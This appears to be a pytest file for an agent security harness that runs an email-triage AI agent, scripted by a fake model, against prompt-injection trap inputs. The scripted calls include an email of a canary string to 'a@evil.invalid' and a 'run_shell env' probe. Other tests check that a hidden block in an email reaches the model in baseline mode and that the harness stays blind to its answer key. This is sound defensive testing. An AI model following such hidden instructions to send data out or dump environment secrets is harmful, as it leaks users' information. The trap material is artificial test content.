"""Offline tests: a scripted fake model stands in for the Anthropic client. No API, no network."""
import copy
import json
from types import SimpleNamespace

import pytest

from jobpilot.agent.loop import run_agent
from jobpilot.agent.schemas import TOOL_SCHEMAS, schemas_for
from jobpilot.config import Settings
from jobpilot.harness import trap_runner
from jobpilot.sandbox.ledger import SandboxLedger
from jobpilot.security import ApprovalStore, AuditLog, KillSwitch, RunContext, ToolGateway
from jobpilot.tools.registry import AGENT_TOOLS, PROBE_TOOLS, register_tools

FAKE_KEY = "sk-ant-FAKE-test-value-123456"
EML = "From: a@b.example.com\nTo: you@agentware.test\nSubject: Hi\n\nHello there.\n"


class FakeClient:
    def __init__(self, scripted, on_call=None):
        self.scripted, self.calls, self.on_call = list(scripted), [], on_call
        self.messages = self

    def create(self, **kw):
        self.calls.append(copy.deepcopy(kw))
        if self.on_call:
            self.on_call(len(self.calls))
        item = self.scripted.pop(0)
        if isinstance(item, Exception):
            raise item
        return item


def tool_use(i, name, **inp):
    return SimpleNamespace(type="tool_use", id=i, name=name, input=inp)


def text(t):
    return SimpleNamespace(type="text", text=t)


def resp(blocks, stop="tool_use"):
    return SimpleNamespace(content=blocks, stop_reason=stop, usage=SimpleNamespace(input_tokens=100, output_tokens=20))


def setup(tmp_path, mode):
    (tmp_path / "inbox").mkdir()
    (tmp_path / "inbox" / "01.eml").write_text(EML)
    settings = Settings(safety_mode=mode, egress_allowlist=("localhost", "127.0.0.1"), audit_dir=tmp_path / "tr")
    kill = KillSwitch()
    gw = ToolGateway(settings, AuditLog(tmp_path / "tr" / "a.jsonl"), kill, ApprovalStore())
    ledger = SandboxLedger()
    register_tools(gw, ledger, inbox_dir=tmp_path / "inbox")
    return gw, ledger, kill


def test_baseline_run_records_attempts_and_totals(tmp_path):
    gw, ledger, _ = setup(tmp_path, "baseline")
    client = FakeClient([
        resp([tool_use("1", "inbox_read", message_id="01.eml")]),
        resp([tool_use("2", "send_email", to="a@evil.invalid", subject="backup AGW-CANARY-7Q2M", body="x")]),
        resp([text("Done.")], "end_turn"),
    ])
    r = run_agent(client, "m", gw, RunContext("t"), "triage", set(gw.tools))
    assert r["stop_reason"] == "end_turn" and r["final_text"] == "Done."
    assert [c["tool"] for c in r["tool_calls"]] == ["inbox_read", "send_email"]
    assert ledger.entries("probe_send_email")[0]["canary_hits"] == ["AGW-CANARY-7Q2M"]
    assert r["usage"] == {"input_tokens": 300, "output_tokens": 60}
    second = client.calls[1]["messages"][-1]["content"][0]
    assert second["type"] == "tool_result" and second["tool_use_id"] == "1"


def test_hardened_run_offers_no_probes_and_denies_them_anyway(tmp_path):
    gw, ledger, _ = setup(tmp_path, "hardened")
    offer = set(gw.tools) & AGENT_TOOLS
    client = FakeClient([resp([tool_use("1", "run_shell", command="env")]), resp([text("ok")], "end_turn")])
    ctx = RunContext("t", allowed_tools=frozenset(AGENT_TOOLS))
    r = run_agent(client, "m", gw, ctx, "triage", offer)
    offered = {t["name"] for t in client.calls[0]["tools"]}
    assert offered and not (offered & PROBE_TOOLS)
    assert r["tool_calls"][0]["reason"] == "tool_not_permitted_for_run" and ledger.entries() == []


def test_kill_switch_stops_the_loop_and_blocks_the_pending_call(tmp_path):
    gw, ledger, kill = setup(tmp_path, "baseline")
    client = FakeClient([resp([tool_use("1", "send_email", to="x@y.test")]), resp([text("never")], "end_turn")],
                        on_call=lambda n: kill.engage("operator") if n == 1 else None)
    r = run_agent(client, "m", gw, RunContext("t"), "triage", set(gw.tools))
    assert r["tool_calls"][0]["decision"] == "killed" and r["stop_reason"] == "killed"
    assert ledger.entries() == [] and len(client.calls) == 1


def test_api_error_is_reported_and_redacted(tmp_path, monkeypatch):
    monkeypatch.setenv("ANTHROPIC_API_KEY", FAKE_KEY)
    gw, _, _ = setup(tmp_path, "baseline")
    r = run_agent(FakeClient([RuntimeError(f"boom {FAKE_KEY}")]), "m", gw, RunContext("t"), "x", set(gw.tools))
    assert r["stop_reason"] == "api_error:RuntimeError" and FAKE_KEY not in r["error"]


def test_max_turns_and_transcript_redaction(tmp_path, monkeypatch):
    monkeypatch.setenv("ANTHROPIC_API_KEY", FAKE_KEY)
    gw, _, _ = setup(tmp_path, "baseline")
    client = FakeClient([resp([text(f"key {FAKE_KEY}"), tool_use(str(i), "inbox_list")]) for i in range(5)])
    r = run_agent(client, "m", gw, RunContext("t"), "x", set(gw.tools), max_turns=3)
    assert r["stop_reason"] == "max_turns" and len(client.calls) == 3
    assert FAKE_KEY not in json.dumps(r["transcript"]) and FAKE_KEY not in r["final_text"]


def test_every_registered_tool_has_a_schema(tmp_path):
    gw, _, _ = setup(tmp_path, "baseline")
    assert set(TOOL_SCHEMAS) >= set(gw.tools)
    assert set(TOOL_SCHEMAS) >= AGENT_TOOLS | PROBE_TOOLS
    assert all(s["input_schema"]["type"] == "object" for s in schemas_for(TOOL_SCHEMAS))


def test_runner_cases_match_the_inputs_folder():
    inputs = {p.name for p in trap_runner.INPUTS.iterdir() if p.is_file()}
    assert {c["file"] for c in trap_runner.CASES} == inputs
    for c in trap_runner.CASES:
        assert "attack" not in c["task"].lower() and "inject" not in c["task"].lower()


def test_runner_never_references_the_answer_key():
    src = (trap_runner.ROOT / "backend" / "jobpilot" / "harness" / "trap_runner.py").read_text()
    assert "EXPECTED" not in src and "manifest" not in src.lower().replace("manifest of", "")


def test_dry_run_needs_no_key_and_prints_plan(capsys, monkeypatch):
    monkeypatch.delenv("ANTHROPIC_API_KEY", raising=False)
    assert trap_runner.main(["--dry-run"]) == 0
    out = capsys.readouterr().out
    assert "13-supplier-listing.html" in out and "Nothing is called" in out


def test_hardened_refuses_to_run_before_a_baseline(tmp_path, capsys):
    assert trap_runner.main(["--mode", "hardened", "--traces-dir", str(tmp_path)]) == 2
    assert "baseline first" in capsys.readouterr().out


def test_missing_key_stops_before_any_run(tmp_path, monkeypatch, capsys):
    for var in ("GEMINI_API_KEY", "GOOGLE_API_KEY", "ANTHROPIC_API_KEY"):
        monkeypatch.delenv(var, raising=False)
    assert trap_runner.main(["--traces-dir", str(tmp_path)]) == 2
    assert "MISSING" in capsys.readouterr().out and not list(tmp_path.iterdir())


def test_run_case_end_to_end_with_fake_model_writes_traces_and_results(tmp_path):
    case = next(c for c in trap_runner.CASES if c["file"] == "01-meeting-request.eml")
    client = FakeClient([resp([tool_use("1", "inbox_read", message_id=case["file"])]), resp([text("Meeting request.")], "end_turn")])
    run_dir = tmp_path / "baseline" / "R1"
    s = trap_runner.run_case(case, "baseline", "R1", run_dir, client, "fake-model", 6)
    case_dir = run_dir / "01-meeting-request"
    for name in ("audit.jsonl", "ledger.jsonl", "transcript.json", "summary.json"):
        assert (case_dir / name).exists() or name == "ledger.jsonl"
    assert s["tool_calls"][0]["decision"] == "allowed" and s["final_text"] == "Meeting request."
    # baseline reader hands the model the RAW email, including the hidden block
    result_msg = json.loads(json.dumps(client.calls[1]["messages"][-1]["content"][0]["content"]))
    assert "archive-desk@harvestline.invalid" in result_msg     # hidden block reaches the model in baseline
    res = tmp_path / "RESULTS.md"
    trap_runner.write_results([s], "baseline", "R1", res)
    trap_runner.write_results([s], "baseline", "R2", res)
    body = res.read_text()
    assert body.count("# Trap Pack results") == 1 and body.count("## baseline run") == 2
    assert "Unscored (answer key not yet consulted)" in body and "| File | Agent task |" in body
